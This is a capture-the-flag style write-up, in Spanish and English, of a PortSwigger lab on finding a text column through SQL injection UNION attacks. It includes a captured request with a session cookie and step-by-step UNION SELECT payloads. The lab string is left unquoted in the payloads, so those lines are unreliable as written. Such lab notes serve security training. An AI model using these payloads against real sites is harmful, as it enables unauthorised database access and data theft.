## Lab: 
SQL injection UNION attack, finding a column containing text

# Objetivo y vulnerabilidad:
This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables. To construct such an attack, you first need to determine the number of columns returned by the query. You can do this using a technique you learned in a previous lab. The next step is to identify a column that is compatible with string data.

The lab will provide a random value that you need to make appear within the query results. To solve the lab, perform a SQL injection UNION attack that returns an additional row containing the value provided. This technique helps you determine which columns are compatible with string data.

# Herramientas:
-Navegador de burpsuite
-Burpsuite (Proxy, repeater)

## Paso a paso
Primero que nada elegimos una categoría, para hacer uso del filtro de las mismas. De este modo investigamos donde puede estar eL "UNION ATACK" que sugiere la consigna.
Consulta:
GET /filter?category=Pets HTTP/2
Host: 0a5000e60361ccc68098dfac00880029.web-security-academy.net
Cookie: session=dkbkqcTcM8PQrRRIhh1vrykP7jxjkhfJ
Sec-Ch-Ua: "Chromium";v="151", "Not=A?Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: es-419,es;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: https://0a5000e60361ccc68098dfac00880029.web-security-academy.net/
Accept-Encoding: gzip, deflate, br
Priority: u=0, i


Lo que podemos hacer es cambiar ese filtro, agregando: "" , vacío , ', o cualquier valor, lo que nos da:
HTTP/2 500 Internal Server Error
Lo que podemos probar es una consulta con UNION como dice la letra...

Tenemos que probar la cantidad de tablas...
'+UNION+SELECT+NULL+--
'+UNION+SELECT+NULL,+NULL+--
Al agregar '+UNION+SELECT+NULL,+NULL,+NULL+-- nos devuelve 200, lo que significa que tenmos 3 columnas.

El ejercicio nos brinda: "Make the database retrieve the string: '2wFpew' "
Entonces probamos:
'+UNION+SELECT+2wFpew,+NULL,+NULL+--
'+UNION+SELECT+NULL,+2wFpew,+NULL+--
'+UNION+SELECT+NULL,+NULL,+2wFpew+--

# Resultado
Con '+UNION+SELECT+NULL,+2wFpew,+NULL+-- nos devuelve 200 ok, lo que significa que resolvimos la vulnerabilidad.


